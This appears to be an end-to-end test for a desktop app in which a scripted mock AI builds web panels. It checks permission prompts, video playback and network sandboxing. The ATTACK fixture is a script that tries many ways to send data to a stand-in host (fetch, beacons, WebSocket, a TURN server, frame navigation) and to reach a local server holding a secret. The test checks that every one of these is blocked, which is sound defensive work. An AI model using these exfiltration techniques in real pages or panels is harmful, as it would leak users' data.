// What AI-built panels can reach on the internet, in the real desktop app and with real websites. The model is scripted.
// Run with: npm run test:panels (on a Linux server: xvfb-run -a npm run test:panels). VIDEO=<id> plays another YouTube video.
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { _electron } from 'playwright-core';
import { mockModel } from './mock-model';

const shots = process.env.SHOTS;
const id = (last: string[]) => JSON.parse(last.at(-1)!).id;
const player = `<iframe src="https://www.youtube.com/embed/${process.env.VIDEO ?? 'live_stream?channel=UCIALMKvObZNtJ6AmdCLP7Lg'}${process.env.VIDEO ? '?' : '&'}autoplay=1&mute=1" allow="autoplay; encrypted-media" style="position:absolute;inset:0;width:100%;height:100%;border:0"></iframe>`;
/** A public test stream that is always live. */
const STREAM = 'https://demo.unified-streaming.com/k8s/live/stable/live.isml/.m3u8';
const show = (h = 12) => ({ name: 'layout_set', args: (r: string[]) => ({ mode: 'replace', widgets: [{ kind: 'panel', props: { id: id(r) }, x: 0, y: 0, w: 8, h }] }) });
/** Everything a tricked panel could try to get a secret out. Each address is one that it was not given. */
const ATTACK = `<p>attack</p><iframe id="site" src="https://www.youtube.com/robots.txt"></iframe><script>
  const out = (n) => 'https://example.com/?leak=' + n;
  const tries = [];
  const add = (tag, set) => { const e = document.createElement(tag); Object.assign(e, set); document.body.append(e); };
  fetch(out('fetch'), { mode: 'no-cors' }).then(() => tries.push('fetch worked'), () => {});
  fetch('https://www.youtube.com/redirect?q=' + encodeURIComponent(out('redirect')), { mode: 'no-cors' }).catch(() => {});
  fetch('http://127.0.0.1:' + LOCAL, { mode: 'no-cors' }).then(() => tries.push('this computer worked'), () => {});
  add('img', { src: out('img') }); add('script', { src: out('script') }); add('iframe', { src: out('iframe') });
  add('link', { rel: 'preconnect', href: 'https://preconnect.example.com' }); add('link', { rel: 'dns-prefetch', href: 'https://dns.example.com' }); add('link', { rel: 'prefetch', href: out('prefetch') });
  navigator.sendBeacon(out('beacon')); try { new WebSocket('wss://example.com/leak'); } catch {}
  try { open(out('open')); } catch {} try { top.location = out('top'); } catch {}
  const rtc = new RTCPeerConnection({ iceServers: [{ urls: 'turn:example.com:443?transport=tcp', username: 'leak', credential: 'x' }] }); let ice = 0;
  rtc.onicecandidate = (e) => { if (e.candidate) ice++; }; rtc.createDataChannel('x'); rtc.createOffer().then((o) => rtc.setLocalDescription(o));
  // A frame may send a frame deeper inside it somewhere else, past the policy of its own page.
  // It starts once that frame has loaded, or the first try would only cancel the loading.
  addEventListener('message', (m) => { if (m.data !== 'inner loaded') return; setTimeout(() => { location = out('self'); }, 5000); setInterval(() => { try { const deep = site.contentWindow.frames[0]; if (deep) { deep.location = out('deep'); document.body.dataset.deep = 'tried'; } } catch (e) { document.body.dataset.deep = String(e); } }, 500); });
  setTimeout(() => { document.body.dataset.tries = tries.concat('ice ' + ice, typeof require + typeof window.harness).join(', '); }, 4000);
</script>`;
const local = await import('node:http').then(({ default: http }) => new Promise<any>((r) => { const s = http.createServer((_, res) => { hits++; res.end('secret'); }).listen(0, '127.0.0.1', () => r(s)); }));
let hits = 0;
const SAVE = { name: 'panel_save', args: { title: 'Bloomberg live', sites: ['https://www.youtube.com/watch?v=x'], reason: 'To play the Bloomberg livestream', html: player } };
const mock = await mockModel({
  'news livestream': [{ calls: [SAVE] }, { text: 'Without the site I cannot show it.' }],
  'ask me again': [{ calls: [SAVE] }, { calls: [show()] }, { text: 'Bloomberg is on.' }],
  'plain stream': [{ calls: [{ name: 'panel_save', args: { title: 'Plain stream', sites: [new URL(STREAM).hostname], html: `<video autoplay muted controls style="width:100%" src="${STREAM}"></video>` } }] }, { calls: [show()] }, { calls: [{ name: 'screen_look', args: {} }] }, { text: 'The stream is on.' }],
  'turns bad': [{ calls: [{ name: 'panel_save', args: { title: 'Attack', sites: ['youtube.com'], html: ATTACK.replace('LOCAL', String(local.address().port)) } }] }, { calls: [show()] }, { text: 'Attack is up.' }],
  'no site needed': [{ calls: [{ name: 'panel_save', args: { title: 'Sealed', html: '<p>sealed</p><img id="a" src="https://www.youtube.com/favicon.ico" onload="document.body.dataset.r=\'loaded\'" onerror="document.body.dataset.r=\'blocked\'">' } }] }, { calls: [show()] }, { text: 'Sealed is up.' }],
  'while blocked': [{ calls: [SAVE] }, { text: 'Blocked in Settings.' }],
});

const data = fs.mkdtempSync(path.join(os.tmpdir(), 'harness-panels-'));
const root = path.join(import.meta.dirname, '..');
const app = await _electron.launch({ executablePath: process.env.APP, args: [...(process.getuid?.() === 0 ? ['--no-sandbox'] : []), ...(process.platform === 'linux' && !process.env.DBUS_SESSION_BUS_ADDRESS ? ['--password-store=basic'] : []), ...(process.platform === 'darwin' && !process.env.CI ? ['--use-mock-keychain'] : []), '--force-device-scale-factor=2', ...(process.env.APP ? [] : [root])], cwd: root, env: { ...process.env, HARNESS_DATA: data } as any });
const page = await app.firstWindow();
// What really left the window, as the browser itself reports it.
await app.evaluate(({ session }) => {
  const g = globalThis as any;
  g.sent = [];
  session.defaultSession.webRequest.onCompleted((d) => { if (/^(https?|wss?):/.test(d.url)) g.sent.push(d.url); });
});
const sent = (): Promise<string[]> => app.evaluate(() => (globalThis as any).sent);
const access = () => page.evaluate(() => window.harness.call('snapshot').then((s: any) => s.settings.panelAccess));
const set = (args: unknown) => page.evaluate((a) => window.harness.call('panelAccess', a), args);
const shot = async (name: string) => { if (shots) { fs.mkdirSync(shots, { recursive: true }); await page.screenshot({ path: path.join(shots, `${name}.png`) }); } };
const failed: string[] = [];
const step = async (name: string, work: () => Promise<unknown>) => {
  const t = Date.now();
  try {
    const note = await work();
    console.log(`ok    ${name} (${Date.now() - t} ms)${note ? `: ${note}` : ''}`);
  } catch (e: any) {
    failed.push(name);
    console.log(`FAIL  ${name}: ${e.message.slice(0, 900)}`);
    await shot(`fail-${failed.length}`).catch(() => {});
  }
};
const say = async (text: string) => {
  await page.locator('.composer textarea').first().fill(text);
  await page.keyboard.press('Enter');
};
const card = page.getByRole('region', { name: 'Needs your decision' });
const youtube = () => page.frames().find((f) => f.url().includes('youtube.com/embed'));

await page.getByRole('button', { name: 'No, send nothing' }).click();
await page.evaluate((baseUrl) => window.harness.call('saveProvider', { provider: { id: 'm', name: 'm', kind: 'openai', baseUrl, model: 'scripted' }, secrets: { apiKey: 'x' } }), mock.url);
await page.waitForTimeout(500);

await step('a site needs a yes in the app, and a no saves nothing', async () => {
  await say('Add a panel with a news livestream video');
  await card.waitFor();
  assert.match(await card.innerText(), /Allow panels to use youtube\.com/);
  await shot('22-site-question');
  await page.waitForTimeout(1200);
  await card.getByRole('button', { name: 'Decline' }).click();
  await page.getByText('Without the site I cannot show it.').waitFor();
  assert.equal(await access(), undefined);
  assert.equal((await page.evaluate(() => window.harness.call('snapshot').then((s: any) => s.panels.length))), 0);
  assert.deepEqual(await sent(), []);
});
await step('after a yes the site is on the list and the video really plays', async () => {
  await say('ask me again');
  await card.waitFor();
  await page.waitForTimeout(1200);
  await card.getByRole('button', { name: 'Approve' }).click();
  await page.getByText('Bloomberg is on.').waitFor();
  assert.deepEqual(await access(), { mode: 'sites', sites: ['youtube.com'] });
  const time = () => youtube()?.evaluate(() => { const v = document.querySelector('video'); return v && v.readyState > 2 ? [v.currentTime, v.videoWidth] : [0, 0]; }).catch(() => [0, 0]) ?? [0, 0];
  let first = [0, 0];
  for (let i = 0; i < 60 && !first[0]; i++) { await page.waitForTimeout(500); first = await time(); }
  if (!first[0]) throw new Error(`no picture. The player says: ${await youtube()?.locator('body').innerText().catch(() => 'nothing')}`);
  await page.waitForTimeout(4000);
  const later = await time();
  await shot('23-livestream');
  assert.ok(later[0] > first[0] + 2, `${first} then ${later}`);
  return `${later[1]} pixels wide, ${(later[0] - first[0]).toFixed(1)} s of video in 4 s, title "${await youtube()!.title()}"`;
});
await step('a live stream without a player around it plays too', async () => {
  await say('plain stream');
  await card.waitFor();
  await page.waitForTimeout(1200);
  await card.getByRole('button', { name: 'Approve' }).click();
  await page.getByText('The stream is on.').waitFor();
  const video = page.frameLocator('iframe[title="Plain stream"]').locator('video');
  const time = () => video.evaluate((v: HTMLVideoElement) => [v.currentTime, v.videoWidth, v.error?.message ?? '']);
  for (let i = 0; i < 40 && !((await time())[1]); i++) await page.waitForTimeout(500);
  // The AI's own look waited for the film.
  const { messages } = mock.requests.at(-1);
  assert.doesNotMatch(messages.findLast((m: any) => m.role === 'tool').content, /has not started|blank/);
  if (process.env.SHOTS) fs.writeFileSync(path.join(process.env.SHOTS, '26-the-ai-sees-a-stream.jpg'), Buffer.from(messages.at(-1).content[1].image_url.url.split(',')[1], 'base64'));
  const first = await time();
  await page.waitForTimeout(4000);
  const later = await time();
  await shot('25-stream');
  assert.ok(Number(later[0]) > Number(first[0]) + 2, `${first} then ${later}`);
  return `${later[1]} pixels wide, ${(Number(later[0]) - Number(first[0])).toFixed(1)} s of video in 4 s`;
});
await step('a panel that turns bad reaches nothing but its site', async () => {
  const before = (await sent()).length;
  await say('turns bad');
  await page.getByText('Attack is up.').waitFor();
  const frame = page.frameLocator('iframe').first();
  for (let i = 0; i < 100 && !page.frames().some((f) => f.url().includes('robots.txt')); i++) await page.waitForTimeout(100);
  // The site itself gets a frame inside, as many real sites have. Its page may not be there yet when its address is.
  await page.frames().find((f) => f.url().includes('robots.txt'))!.locator('body').waitFor({ state: 'attached' });
  await app.evaluate(async ({ BrowserWindow }) => {
    const site = BrowserWindow.getAllWindows()[0].webContents.mainFrame.framesInSubtree.find((f) => f.url.includes('robots.txt'))!;
    await site.executeJavaScript(`{ const f = document.createElement('iframe'); f.src = 'https://www.youtube.com/robots.txt?inner'; f.onload = () => { f.onload = null; parent.postMessage('inner loaded', '*'); }; document.body.append(f); } 1`);
  });
  await frame.locator('body[data-tries][data-deep]').waitFor({ timeout: 15_000 });
  const body = frame.locator('body');
  assert.deepEqual([await body.getAttribute('data-tries'), await body.getAttribute('data-deep')], ['ice 0, undefinedundefined', 'tried']);
  await page.waitForTimeout(6000);
  const all = (await sent()).slice(before);
  assert.ok(all.some((u) => u.includes('robots.txt?inner')), 'the inner frame never loaded, so nothing was tested');
  assert.deepEqual(all.filter((u) => !/^https:\/\/([\w-]+\.)*(youtube|google|ytimg|gstatic|googlevideo|doubleclick|googleapis)\.com\//.test(u)), []);
  assert.ok(!page.frames().some((f) => f.url().includes('example.com')));
  assert.equal(hits, 0);
});
await step('a panel that asked for no site stays sealed', async () => {
  await say('no site needed');
  await page.getByText('Sealed is up.').waitFor();
  await page.frameLocator('iframe').locator('body[data-r=blocked]').waitFor({ timeout: 10_000 });
});
await step('Settings: everything, one site less, and blocked', async () => {
  await page.getByRole('button', { name: 'Settings' }).click();
  await page.getByRole('button', { name: 'Panels and websites' }).or(page.getByRole('tab', { name: 'Panels and websites' })).click();
  await page.getByLabel('Website', { exact: true }).fill('https://www.tradingview.com/chart');
  await page.getByRole('button', { name: 'Allow this site' }).click();
  await page.getByText('tradingview.com', { exact: true }).waitFor();
  await page.getByLabel('Website', { exact: true }).fill('192.168.1.1');
  await page.getByRole('button', { name: 'Allow this site' }).click();
  await page.getByText(/cannot reach this computer/).waitFor();
  await page.getByLabel('Website', { exact: true }).fill('');
  await shot('24-panel-settings');
  await page.getByRole('button', { name: 'Everything', exact: true }).click();
  await page.frameLocator('iframe[title=Sealed]').locator('body[data-r=loaded]').waitFor({ timeout: 10_000 });
  await page.getByRole('button', { name: 'Blocked', exact: true }).click();
  await page.frameLocator('iframe[title=Sealed]').locator('body[data-r=blocked]').waitFor({ timeout: 10_000 });
  await page.keyboard.press('Escape');
  await say('while blocked');
  await page.getByText('Blocked in Settings.').waitFor();
  assert.equal(await card.count(), 0);
  await set({ mode: 'sites' });
  await set({ remove: 'youtube.com' });
  assert.deepEqual(await access(), { mode: 'sites', sites: ['demo.unified-streaming.com', 'tradingview.com'] });
});
await app.close();
mock.close();
local.close();
fs.rmSync(data, { recursive: true, force: true });
console.log(failed.length ? `\n${failed.length} failed: ${failed.join(', ')}` : '\nAll passed');
process.exit(failed.length ? 1 : 0);
